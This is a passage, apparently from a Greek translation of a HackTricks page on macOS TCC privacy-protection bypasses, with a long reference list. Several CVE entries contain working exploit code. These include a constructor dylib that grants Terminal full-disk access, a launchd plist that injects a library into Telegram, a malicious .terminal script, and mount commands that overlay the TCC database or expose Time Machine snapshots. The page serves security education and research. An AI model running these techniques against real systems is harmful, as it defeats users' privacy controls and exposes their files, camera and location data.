Αυτό το δυαδικό αρχείο επέτρεπε τη φόρτωση **προσθηκών τρίτων** από τον φάκελο `/Library/Audio/Plug-Ins/HAL`. Επομένως, ήταν δυνατό να **φορτωθεί μια πρόσθετη λειτουργική μονάδα και να γίνει κατάχρηση των δικαιωμάτων TCC** με αυτό το PoC:<sup>[[13]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <Security/Security.h>

extern void TCCAccessSetForBundleIdAndCodeRequirement(CFStringRef TCCAccessCheckType, CFStringRef bundleID, CFDataRef requirement, CFBooleanRef giveAccess);

void add_tcc_entry() {
    CFStringRef TCCAccessCheckType = CFSTR("kTCCServiceSystemPolicyAllFiles");

    CFStringRef bundleID = CFSTR("com.apple.Terminal");
    CFStringRef pureReq = CFSTR("identifier \"com.apple.Terminal\" and anchor apple");
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(pureReq, kSecCSDefaultFlags, &requirement);
    CFDataRef requirementData = NULL;
    SecRequirementCopyData(requirement, kSecCSDefaultFlags, &requirementData);

    TCCAccessSetForBundleIdAndCodeRequirement(TCCAccessCheckType, bundleID, requirementData, kCFBooleanTrue);
}

__attribute__((constructor)) static void constructor(int argc, const char **argv) {

    add_tcc_entry();

    NSLog(@"[+] Exploitation finished...");
    exit(0);
```

Για περισσότερες πληροφορίες, δείτε την [**αρχική αναφορά**](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/).<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="device-abstraction-layer-dal-plug-ins"></span>Πρόσθετες λειτουργικές μονάδες Device Abstraction Layer (DAL)

Οι εφαρμογές συστήματος που ανοίγουν ροή κάμερας μέσω του Core Media I/O (εφαρμογές με **`kTCCServiceCamera`**) φορτώνουν **αυτές τις πρόσθετες λειτουργικές μονάδες μέσα στη διεργασία** , οι οποίες βρίσκονται στο `/Library/CoreMediaIO/Plug-Ins/DAL` (δεν περιορίζεται από το SIP).

Αρκεί να αποθηκευτεί εκεί μια βιβλιοθήκη με τον συνηθισμένο **κατασκευαστή** για να γίνει **έγχυση κώδικα**.

Αρκετές εφαρμογές της Apple ήταν ευάλωτες σε αυτό.

### Firefox

Η εφαρμογή Firefox είχε τα δικαιώματα entitlement `com.apple.security.cs.disable-library-validation` και `com.apple.security.cs.allow-dyld-environment-variables`:<sup>[[14]](#references)</sup>

```xml
codesign -d --entitlements :- /Applications/Firefox.app
Executable=/Applications/Firefox.app/Contents/MacOS/firefox

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "https://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
    <key>com.apple.security.cs.disable-library-validation</key>
    <true/>
    <key>com.apple.security.cs.allow-dyld-environment-variables</key><true/>
    <true/>
    <key>com.apple.security.device.audio-input</key>
    <true/>
    <key>com.apple.security.device.camera</key>
    <true/>
    <key>com.apple.security.personal-information.location</key>
    <true/>
    <key>com.apple.security.smartcard</key>
    <true/>
</dict>
</plist>
```

Για περισσότερες πληροφορίες σχετικά με το πώς μπορείτε να το εκμεταλλευτείτε εύκολα, [**δείτε την αρχική αναφορά**](https://wojciechregula.blog/post/how-to-rob-a-firefox/).<sup>[[14]](#references)</sup>

### CVE-2020-10006

Το δυαδικό αρχείο `/system/Library/Filesystems/acfs.fs/Contents/bin/xsanctl` είχε τα δικαιώματα entitlement **`com.apple.private.tcc.allow`** και **`com.apple.security.get-task-allow`**, τα οποία επέτρεπαν την έγχυση κώδικα στη διεργασία και τη χρήση των προνομίων TCC.

### CVE-2023-26818 - Telegram

Το Telegram είχε τα δικαιώματα **`com.apple.security.cs.allow-dyld-environment-variables`** και **`com.apple.security.cs.disable-library-validation`**, οπότε ήταν δυνατό να γίνει κατάχρηση αυτών για **πρόσβαση στα δικαιώματά του** , όπως για παράδειγμα η εγγραφή με την κάμερα. Μπορείτε να [**βρείτε το payload στην τεχνική αναφορά**](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/).<sup>[[15]](#references)</sup>

Σημειώστε ότι, για να χρησιμοποιηθεί η μεταβλητή περιβάλλοντος για τη φόρτωση μιας βιβλιοθήκης, δημιουργήθηκε ένα **προσαρμοσμένο plist** για την εισαγωγή αυτής της βιβλιοθήκης και χρησιμοποιήθηκε το **`launchctl`** για την εκκίνησή της:<sup>[[15]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
       <key>Label</key>
        <string>com.telegram.launcher</string>
        <key>RunAtLoad</key>
        <true/>
        <key>EnvironmentVariables</key>
        <dict>
          <key>DYLD_INSERT_LIBRARIES</key>
          <string>/tmp/telegram.dylib</string>
        </dict>
        <key>ProgramArguments</key>
        <array>
  <string>/Applications/Telegram.app/Contents/MacOS/Telegram</string>
        </array>
        <key>StandardOutPath</key>
        <string>/tmp/telegram.log</string>
        <key>StandardErrorPath</key>
        <string>/tmp/telegram.log</string>
</dict>
</plist>
```

```bash
launchctl load com.telegram.launcher.plist
```

## <span class="translation-source-anchor" id="by-open-invocations"></span>Μέσω κλήσεων του open

Είναι δυνατό να κληθεί το **`open`** ακόμη και μέσα σε sandbox

### <span class="translation-source-anchor" id="terminal-scripts"></span>Σενάρια Terminal

Είναι αρκετά συνηθισμένο να παραχωρείται στο Terminal **Πλήρης πρόσβαση στον δίσκο (FDA)**, τουλάχιστον σε υπολογιστές που χρησιμοποιούνται από τεχνικούς. Είναι επίσης δυνατό να εκτελεστούν σενάρια **`.terminal`** μέσω αυτού.

Τα σενάρια **`.terminal`** είναι αρχεία plist όπως το παρακάτω, με την εντολή προς εκτέλεση στο κλειδί **`CommandString`** :

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
    <key>CommandString</key>
    <string>cp ~/Desktop/private.txt /tmp/;</string>
    <key>ProfileCurrentVersion</key>
    <real>2.0600000000000001</real>
    <key>RunCommandAsShell</key>
    <false/>
    <key>name</key>
    <string>exploit</string>
    <key>type</key>
    <string>Window Settings</string>
</dict>
</plist>
```

Μια εφαρμογή θα μπορούσε να γράψει ένα σενάριο Terminal σε μια τοποθεσία όπως η /tmp και να το εκκινήσει με μια εντολή όπως:

```objectivec
// Write plist in /tmp/tcc.terminal
[...]
NSTask *task = [[NSTask alloc] init];
NSString * exploit_location = @"/tmp/tcc.terminal";
task.launchPath = @"/usr/bin/open";
task.arguments = @[@"-a", @"/System/Applications/Utilities/Terminal.app",
exploit_location]; task.standardOutput = pipe;
[task launch];
```

## <span class="translation-source-anchor" id="by-mounting"></span>Μέσω προσάρτησης

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - Παράκαμψη TCC και κλιμάκωση προνομίων μέσω mount_apfs

**Οποιοσδήποτε χρήστης** (ακόμη και χωρίς προνόμια) μπορεί να δημιουργήσει και να προσαρτήσει ένα στιγμιότυπο του Time Machine και να **αποκτήσει πρόσβαση σε ΟΛΑ τα αρχεία** αυτού του στιγμιότυπου.\
Το **μόνο προνόμιο** που απαιτείται είναι η εφαρμογή που χρησιμοποιείται (όπως το `Terminal`) να έχει πρόσβαση **Πλήρους πρόσβασης στον δίσκο** (FDA) (`kTCCServiceSystemPolicyAllfiles`), η οποία πρέπει να παραχωρηθεί από διαχειριστή.<sup>[[2]](#references)</sup>

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

Μια πιο λεπτομερής εξήγηση [**υπάρχει στην αρχική αναφορά**](https://theevilbit.github.io/posts/cve_2020_9771/).<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---mount-over-tcc-file"></span>CVE-2021-1784 & CVE-2021-30808 - Προσάρτηση πάνω από αρχείο TCC

Ακόμη κι αν το αρχείο της βάσης δεδομένων TCC ήταν προστατευμένο, ήταν δυνατό να **προσαρτηθεί ένας νέος φάκελος πάνω από τον κατάλογο** που περιείχε ένα νέο αρχείο TCC.db:

```bash
# CVE-2021-1784
## Mount over Library/Application\ Support/com.apple.TCC
hdiutil attach -owners off -mountpoint Library/Application\ Support/com.apple.TCC test.dmg

# CVE-2021-1784
## Mount over ~/Library
hdiutil attach -readonly -owners off -mountpoint ~/Library /tmp/tmp.dmg
```

```python
# This was the python function to create the dmg
def create_dmg():
    os.system("hdiutil create /tmp/tmp.dmg -size 2m -ov -volname \"tccbypass\" -fs APFS 1>/dev/null")
    os.system("mkdir /tmp/mnt")
    os.system("hdiutil attach -owners off -mountpoint /tmp/mnt /tmp/tmp.dmg 1>/dev/null")
    os.system("mkdir -p /tmp/mnt/Application\ Support/com.apple.TCC/")
    os.system("cp /tmp/TCC.db /tmp/mnt/Application\ Support/com.apple.TCC/TCC.db")
    os.system("hdiutil detach /tmp/mnt 1>/dev/null")
```

Δείτε το **πλήρες exploit** στην [**αρχική τεχνική αναφορά**](https://theevilbit.github.io/posts/cve-2021-30808/).<sup>[[21]](#references)</sup>

### CVE-2024-40855

Όπως εξηγείται στην [αρχική τεχνική αναφορά](https://www.kandji.io/blog/macos-audit-story-part2), αυτό το CVE έκανε κατάχρηση του `diskarbitrationd`.<sup>[[16]](#references)</sup>

Η συνάρτηση `DADiskMountWithArgumentsCommon` του δημόσιου πλαισίου `DiskArbitration` εκτελούσε τους ελέγχους ασφαλείας. Ωστόσο, ήταν δυνατό να παρακαμφθεί με απευθείας κλήση του `diskarbitrationd` και, επομένως, με τη χρήση στοιχείων `../` στη διαδρομή και συμβολικών συνδέσμων.

Αυτό επέτρεψε σε έναν εισβολέα να εκτελέσει αυθαίρετες προσαρτήσεις σε οποιαδήποτε τοποθεσία, ακόμη και πάνω από τη βάση δεδομένων TCC, χάρη στο δικαίωμα `com.apple.private.security.storage-exempt.heritable` του `diskarbitrationd`.

### <span class="translation-source-anchor" id="asr"></span>αναγνώριση ομιλίας

Το εργαλείο **`/usr/sbin/asr`** επέτρεπε την αντιγραφή ολόκληρου του δίσκου και την προσάρτησή του σε άλλη τοποθεσία, παρακάμπτοντας τις προστασίες TCC.

### <span class="translation-source-anchor" id="cve-2022-22655---location-services"></span>CVE-2022-22655 - Υπηρεσίες τοποθεσίας

Οι Υπηρεσίες τοποθεσίας **δεν** αποθηκεύονται σε βάση δεδομένων TCC όπως οι άλλες υπηρεσίες. Τις διαχειρίζεται το `locationd`, το οποίο διατηρεί τη δική του λίστα επιτρεπόμενων στοιχείων στο **`/var/db/locationd/clients.plist`**:<sup>[[4]](#references)</sup>

```bash
# Requires FDA to read
sudo plutil -p /var/db/locationd/clients.plist | head -40
```

Κάθε καταχώριση είναι συσχετισμένη με τον πελάτη (αναγνωριστικό πακέτου ή διαδρομή εκτελέσιμου αρχείου) και περιλαμβάνει πεδία όπως `Authorized`, `BundleId`, `Executable` και `Registered`.<sup>[[4]](#references)</sup>

Το ίδιο το αρχείο `clients.plist` προστατεύεται από το Sandbox/TCC και δεν μπορεί να τροποποιηθεί, ούτε ως root — όμως ο **κατάλογος `/var/db/locationd/` δεν προστατευόταν από προσαρτήσεις**. Έτσι, ένας εισβολέας με δικαιώματα root μπορούσε να δημιουργήσει ένα είδωλο δίσκου που περιείχε το δικό του `clients.plist` (με το δυαδικό αρχείο του επισημασμένο ως `Authorized`), να το προσαρτήσει πάνω από τον κατάλογο και να επανεκκινήσει το `locationd`, ώστε να τεθεί σε ισχύ η πλαστή λίστα επιτρεπόμενων στοιχείων.<sup>[[3]](#references)</sup>

> [!TIP]
> Ακολουθεί το ίδιο μοτίβο με τις παρακάτω παρακάμψεις TCC μέσω `hdiutil`/`mount`: προστατεύεται το *αρχείο* , αλλά όχι ο *κατάλογος στον οποίο βρίσκεται* , οπότε αντικαθιστάτε ολόκληρο τον κατάλογο αντί για το αρχείο.

## <span class="translation-source-anchor" id="by-startup-apps"></span>Μέσω εφαρμογών εκκίνησης


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

## <span class="translation-source-anchor" id="by-grep"></span>Μέσω grep

Σε αρκετές περιπτώσεις, τα αρχεία αποθηκεύουν ευαίσθητες πληροφορίες, όπως email, αριθμούς τηλεφώνου, μηνύματα... σε μη προστατευμένες τοποθεσίες (κάτι που η Apple θεωρεί ευπάθεια).

<figure><img src="../../../../../images/image (474).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="synthetic-clicks"></span>Συνθετικά κλικ

Αυτό δεν λειτουργεί πλέον, αλλά [**λειτουργούσε παλαιότερα**](https://twitter.com/noarfromspace/status/639125916233416704/photo/1)**:**

<figure><img src="../../../../../images/image (29).png" alt=""><figcaption></figcaption></figure>

Ένας ακόμη τρόπος με χρήση [**συμβάντων CoreGraphics**](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf):<sup>[[17]](#references)</sup>

<figure><img src="../../../../../images/image (30).png" alt="" width="563"><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [CVE-2020–9934: Παράκαμψη του πλαισίου Transparency, Consent, and Control (TCC) του macOS](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8)
- [2] [Παράκαμψη των προστασιών απορρήτου χρηστών του macOS TCC κατά λάθος και εκ προθέσεως](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [3] [CVE-2022-22655 - Παράκαμψη των Υπηρεσιών τοποθεσίας TCC (αρχική αναφορά)](https://theevilbit.github.io/posts/cve-2022-22655/)
- [4] [Πού στον κόσμο βρίσκεται η Carmen Sandiego: Κατάχρηση των Υπηρεσιών τοποθεσίας στο macOS](https://slyd0g.medium.com/where-in-the-world-is-carmen-sandiego-abusing-location-services-on-macos-10e9f4eefb71)
- [5] [Jamf Threat Labs - CVE-2024-44131: Παράκαμψη του TCC υποκλέπτει δεδομένα από το iCloud](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)
- [6] [SQLite - `test_sqllog.c` (μεταβλητές περιβάλλοντος SQLITE_ENABLE_SQLLOG)](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)
- [7] [Apple - Δικαίωμα χρήσης μεταβλητών περιβάλλοντος DYLD](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)
- [8] [The Eclectic Light Company - Συμβολαιογραφική επικύρωση: το ενισχυμένο περιβάλλον εκτέλεσης](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)
- [9] [Εντοπίστηκε παράκαμψη TCC zero-day στο κακόβουλο λογισμικό XCSSET](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [10] [OBTS v5.0: «Ό,τι συμβαίνει στο Mac σας, μένει στο iCloud της Apple;!» - Wojciech Regula](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [11] [Νέα ευπάθεια στο macOS, «powerdir», θα μπορούσε να οδηγήσει σε μη εξουσιοδοτημένη πρόσβαση σε δεδομένα χρηστών](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [12] [Αλλαγή του αρχικού καταλόγου και παράκαμψη του TCC, γνωστή και ως CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [13] [Αναπαραγωγή μουσικής και παράκαμψη του TCC, γνωστή και ως CVE-2020-29621](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)
- [14] [Πώς να ληστέψετε μια (Fire)fox](https://wojciechregula.blog/post/how-to-rob-a-firefox/)
- [15] [CVE-2023-26818 - Παράκαμψη του TCC με το Telegram στο macOS](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)
- [16] [Kandji - Αποκάλυψη ευπαθειών της Apple: έλεγχος των diskarbitrationd και storagekitd, Μέρος 2](https://www.kandji.io/blog/macos-audit-story-part2)
- [17] [Patrick Wardle - Objective by the Sea v2.0: Συνθετικά κλικ και παγίδες συμβάντων CoreGraphics](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)
- [18] [breakpointHQ/TCC-ClickJacking - Απόδειξη της ιδέας](https://github.com/breakpointHQ/TCC-ClickJacking)
- [19] [Stack Overflow - Ορισμός μεταβλητών περιβάλλοντος στο OS X](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)
- [20] [theevilbit - CVE-2020-9771: παράκαμψη του TCC και κλιμάκωση προνομίων μέσω του mount_apfs](https://theevilbit.github.io/posts/cve_2020_9771/)
- [21] [theevilbit - CVE-2021-30808: παράκαμψη του TCC με προσάρτηση πάνω από τη βάση δεδομένων TCC](https://theevilbit.github.io/posts/cve-2021-30808/)
- [22] [Πάνω από 20 τρόποι παράκαμψης των μηχανισμών απορρήτου του macOS](https://www.youtube.com/watch?v=W9GxnP8c8FU)
- [23] [Συντριπτική νίκη κατά του TCC - Πάνω από 20 νέοι τρόποι παράκαμψης των μηχανισμών απορρήτου του macOS](https://www.youtube.com/watch?v=a9hsxPdRxsY)
- [24] [Από το Spotlight στο Apple Intelligence — Εκμετάλλευση ενός zero-day για την κλοπή των δεδομένων που τροφοδοτούν την τεχνητή νοημοσύνη του macOS](https://objective-see.org/blog/blog_0x81.html)
{{#include ../../../../../banners/hacktricks-training.md}}
